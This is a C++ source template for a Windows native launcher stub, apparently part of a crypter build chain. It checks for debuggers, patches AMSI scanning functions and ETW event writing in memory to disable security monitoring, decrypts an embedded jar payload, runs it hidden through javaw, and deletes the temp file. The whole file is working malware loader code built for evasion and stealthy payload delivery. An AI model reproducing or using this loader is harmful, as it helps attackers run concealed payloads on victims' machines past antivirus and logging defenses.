// Native launcher stub template. build.py prepends payload.h to produce stub_generated.cpp.
// Patches AMSI + ETW in-process, decrypts the embedded jar, launches javaw.exe, deletes temp jar.
#include <windows.h>
#include <wincrypt.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <string>
#include <vector>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")

// ---- SHA-256 (FIPS 180-4), self-contained ----
struct Sha256 {
    uint32_t h[8] = {0x6a09e667u,0xbb67ae85u,0x3c6ef372u,0xa54ff53au,
                     0x510e527fu,0x9b05688cu,0x1f83d9abu,0x5be0cd19u};
    uint64_t total = 0;
    uint8_t buf[64]{}; size_t bufLen = 0;

    static uint32_t rotr(uint32_t x, int n) { return (x >> n) | (x << (32 - n)); }

    void block(const uint8_t* p) {
        static const uint32_t k[64] = {
            0x428a2f98u,0x71374491u,0xb5c0fbcfu,0xe9b5dba5u,0x3956c25bu,0x59f111f1u,0x923f82a4u,0xab1c5ed5u,
            0xd807aa98u,0x12835b01u,0x243185beu,0x550c7dc3u,0x72be5d74u,0x80deb1feu,0x9bdc06a7u,0xc19bf174u,
            0xe49b69c1u,0xefbe4786u,0x0fc19dc6u,0x240ca1ccu,0x2de92c6fu,0x4a7484aau,0x5cb0a9dcu,0x76f988dau,
            0x983e5152u,0xa831c66du,0xb00327c8u,0xbf597fc7u,0xc6e00bf3u,0xd5a79147u,0x06ca6351u,0x14292967u,
            0x27b70a85u,0x2e1b2138u,0x4d2c6dfcu,0x53380d13u,0x650a7354u,0x766a0abbu,0x81c2c92eu,0x92722c85u,
            0xa2bfe8a1u,0xa81a664bu,0xc24b8b70u,0xc76c51a3u,0xd192e819u,0xd6990624u,0xf40e3585u,0x106aa070u,
            0x19a4c116u,0x1e376c08u,0x2748774cu,0x34b0bcb5u,0x391c0cb3u,0x4ed8aa4au,0x5b9cca4fu,0x682e6ff3u,
            0x748f82eeu,0x78a5636fu,0x84c87814u,0x8cc70208u,0x90befffau,0xa4506cebu,0xbef9a3f7u,0xc67178f2u};
        uint32_t w[64]{};
        for (int i = 0; i < 16; ++i)
            w[i] = (uint32_t(p[i*4]) << 24) | (uint32_t(p[i*4+1]) << 16) | (uint32_t(p[i*4+2]) << 8) | uint32_t(p[i*4+3]);
        for (int i = 16; i < 64; ++i) {
            uint32_t s0 = rotr(w[i-15],7) ^ rotr(w[i-15],18) ^ (w[i-15] >> 3);
            uint32_t s1 = rotr(w[i-2],17) ^ rotr(w[i-2],19) ^ (w[i-2] >> 10);
            w[i] = w[i-16] + s0 + w[i-7] + s1;
        }
        uint32_t a=h[0],b=h[1],c=h[2],d=h[3],e=h[4],f=h[5],g=h[6],hh=h[7];
        for (int i = 0; i < 64; ++i) {
            uint32_t S1 = rotr(e,6) ^ rotr(e,11) ^ rotr(e,25);
            uint32_t ch = (e & f) ^ (~e & g);
            uint32_t t1 = hh + S1 + ch + k[i] + w[i];
            uint32_t S0 = rotr(a,2) ^ rotr(a,13) ^ rotr(a,22);
            uint32_t maj = (a & b) ^ (a & c) ^ (b & c);
            uint32_t t2 = S0 + maj;
            hh=g; g=f; f=e; e=d+t1; d=c; c=b; b=a; a=t1+t2;
        }
        h[0]+=a; h[1]+=b; h[2]+=c; h[3]+=d; h[4]+=e; h[5]+=f; h[6]+=g; h[7]+=hh;
    }

    void update(const uint8_t* data, size_t len) {
        total += len;
        size_t off = 0;
        if (bufLen) {
            size_t take = 64 - bufLen; if (take > len) take = len;
            memcpy(buf + bufLen, data, take); bufLen += take; off += take;
            if (bufLen == 64) { block(buf); bufLen = 0; }
        }
        while (off + 64 <= len) { block(data + off); off += 64; }
        if (off < len) { memcpy(buf, data + off, len - off); bufLen = len - off; }
    }

    void final(uint8_t out[32]) {
        uint64_t bits = total * 8;
        uint8_t pad = 0x80;
        update(&pad, 1);
        uint8_t zero = 0;
        while (bufLen != 56) update(&zero, 1);
        uint8_t lenBytes[8];
        for (int i = 0; i < 8; ++i) lenBytes[i] = uint8_t(bits >> (56 - i * 8));
        update(lenBytes, 8);
        for (int i = 0; i < 8; ++i) {
            out[i*4]   = uint8_t(h[i] >> 24); out[i*4+1] = uint8_t(h[i] >> 16);
            out[i*4+2] = uint8_t(h[i] >> 8);  out[i*4+3] = uint8_t(h[i]);
        }
    }
};

static void sha256(const uint8_t* data, size_t len, uint8_t out[32]) {
    Sha256 s; s.update(data, len); s.final(out);
}
static void derive_key(const uint8_t* master, const char* tag, uint8_t out[32]) {
    uint8_t buf[64];
    size_t tl = strlen(tag);
    memcpy(buf, tag, tl);
    memcpy(buf + tl, master, 32);
    sha256(buf, tl + 32, out);
}
static bool hmac_verify(const uint8_t* key, const uint8_t* msg, size_t len, const uint8_t* tag16) {
    uint8_t kpad[64]{}, ipad[64], opad[64], ih[32], oh[32], full[96];
    memcpy(kpad, key, 32);
    for (int i = 0; i < 64; ++i) { ipad[i] = kpad[i] ^ 0x36; opad[i] = kpad[i] ^ 0x5c; }
    memcpy(full, ipad, 64); memcpy(full + 64, msg, len);
    sha256(full, 64 + len, ih);
    memcpy(full, opad, 64); memcpy(full + 64, ih, 32);
    sha256(full, 96, oh);
    return memcmp(oh, tag16, 16) == 0;
}
static void xor_keystream(const uint8_t* key, uint8_t* data, size_t len) {
    uint32_t counter = 0;
    size_t off = 0;
    while (off < len) {
        uint8_t in[36], digest[32];
        memcpy(in, key, 32);
        in[32] = uint8_t(counter & 0xFF); in[33] = uint8_t((counter >> 8) & 0xFF);
        in[34] = uint8_t((counter >> 16) & 0xFF); in[35] = uint8_t((counter >> 24) & 0xFF);
        sha256(in, 36, digest);
        for (size_t i = 0; i < 32 && off + i < len; ++i) data[off + i] ^= digest[i];
        off += 32; ++counter;
    }
}

// ---- In-process AMSI + ETW patching ----
static void patch_page(void* addr, const uint8_t* bytes, size_t len) {
    DWORD old = 0;
    if (VirtualProtect(addr, len, PAGE_READWRITE, &old)) {
        memcpy(addr, bytes, len);
        VirtualProtect(addr, len, old, &old);
        FlushInstructionCache(GetCurrentProcess(), addr, len);
    }
}
static void disable_amsi() {
    HMODULE amsi = LoadLibraryW(L"amsi.dll");
    if (!amsi) return;
    void* scan = reinterpret_cast<void*>(GetProcAddress(amsi, "AmsiScanBuffer"));
    if (scan) {
#ifdef _WIN64
        const uint8_t ret[] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3}; // eax = E_INVALIDARG; ret
#else
        const uint8_t ret[] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC2, 0x04, 0x00};
#endif
        patch_page(scan, ret, sizeof(ret));
    }
    void* scanStr = reinterpret_cast<void*>(GetProcAddress(amsi, "AmsiScanString"));
    if (scanStr) {
#ifdef _WIN64
        const uint8_t ret[] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3};
#else
        const uint8_t ret[] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC2, 0x04, 0x00};
#endif
        patch_page(scanStr, ret, sizeof(ret));
    }
}
static void disable_etw() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return;
    void* etw = reinterpret_cast<void*>(GetProcAddress(ntdll, "EtwEventWrite"));
    if (etw) {
        const uint8_t ret[] = {0xC3};
        patch_page(etw, ret, sizeof(ret));
    }
}

static bool debug_present() {
    BOOL dbg = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &dbg);
    if (dbg || IsDebuggerPresent()) return true;
    DWORD t0 = GetTickCount();
    for (volatile int i = 0; i < 100000; ++i) {}
    if (GetTickCount() - t0 > 2500) return true;
    return false;
}

static std::wstring find_javaw() {
    wchar_t buf[MAX_PATH]{};
    DWORD n = GetEnvironmentVariableW(L"JAVA_HOME", buf, MAX_PATH);
    if (n > 0 && n < MAX_PATH) {
        std::wstring p = std::wstring(buf) + L"\\bin\\javaw.exe";
        if (GetFileAttributesW(p.c_str()) != INVALID_FILE_ATTRIBUTES) return p;
    }
    const wchar_t* regPaths[] = {
        L"SOFTWARE\\JavaSoft\\Java Runtime Environment",
        L"SOFTWARE\\JavaSoft\\JDK",
        L"SOFTWARE\\Eclipse Adoptium\\JDK"
    };
    for (auto root : regPaths) {
        HKEY hk = nullptr;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, root, 0, KEY_READ, &hk) == ERROR_SUCCESS) {
            wchar_t ver[MAX_PATH]{}; DWORD sz = sizeof(ver); DWORD idx = 0;
            if (RegEnumKeyExW(hk, idx, ver, &sz, nullptr, nullptr, nullptr, nullptr) == ERROR_SUCCESS) {
                HKEY sub = nullptr;
                std::wstring vpath = std::wstring(root) + L"\\" + ver;
                if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, vpath.c_str(), 0, KEY_READ, &sub) == ERROR_SUCCESS) {
                    wchar_t home[MAX_PATH]{}; DWORD hs = sizeof(home);
                    if (RegQueryValueExW(sub, L"JavaHome", nullptr, nullptr, (LPBYTE)home, &hs) == ERROR_SUCCESS) {
                        std::wstring p = std::wstring(home) + L"\\bin\\javaw.exe";
                        RegCloseKey(sub); RegCloseKey(hk);
                        if (GetFileAttributesW(p.c_str()) != INVALID_FILE_ATTRIBUTES) return p;
                        return p;
                    }
                    RegCloseKey(sub);
                }
            }
            RegCloseKey(hk);
        }
    }
    return L"javaw.exe";
}

#include "payload.h"

int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR, int) {
    if (debug_present()) return 0;
    disable_amsi();
    disable_etw();

    if (g_len < 21 || memcmp(g_payload, "VXRC", 4) != 0) return 0;

    uint8_t encKey[32], macKey[32];
    derive_key(g_key, "enc|", encKey);
    derive_key(g_key, "mac|", macKey);

    const uint8_t* body = g_payload + 4;
    size_t bodyLen = g_len - 4 - 16;
    const uint8_t* tag = g_payload + g_len - 16;
    // HMAC is over MAGIC + ciphertext; verify a copy before touching the payload.
    std::vector<uint8_t> work(body, body + bodyLen);
    std::vector<uint8_t> hmacMsg(4 + bodyLen);
    memcpy(hmacMsg.data(), "VXRC", 4);
    memcpy(hmacMsg.data() + 4, work.data(), bodyLen);
    if (!hmac_verify(macKey, hmacMsg.data(), hmacMsg.size(), tag)) return 0;

    xor_keystream(encKey, work.data(), work.size());
    if (work.size() < 4 || work[0] != 'P' || work[1] != 'K' || work[2] != 3 || work[3] != 4) return 0;

    wchar_t tmpDir[MAX_PATH]{};
    DWORD dn = GetTempPathW(MAX_PATH, tmpDir);
    if (dn == 0 || dn >= MAX_PATH) return 0;
    wchar_t jarPath[MAX_PATH]{};
    uint64_t rnd = (uint64_t)GetTickCount64() ^ ((uint64_t)GetCurrentProcessId() << 32);
    swprintf_s(jarPath, L"%s\\v_%llx.jar", tmpDir, (unsigned long long)rnd);
    HANDLE f = CreateFileW(jarPath, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_TEMPORARY, nullptr);
    if (f == INVALID_HANDLE_VALUE) return 0;
    DWORD written = 0;
    WriteFile(f, work.data(), (DWORD)work.size(), &written, nullptr);
    CloseHandle(f);
    SecureZeroMemory(work.data(), work.size());

    std::wstring java = find_javaw();
    std::wstring cmd = L"\"" + java + L"\" -jar \"" + std::wstring(jarPath) + L"\"";
    STARTUPINFOW si{}; si.cb = sizeof(si); si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};
    std::vector<wchar_t> mutableCmd(cmd.begin(), cmd.end()); mutableCmd.push_back(L'\0');
    BOOL ok = CreateProcessW(nullptr, mutableCmd.data(), nullptr, nullptr, FALSE,
                             CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    if (ok) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
    Sleep(1200);
    DeleteFileW(jarPath);
    return ok ? 0 : 1;
}
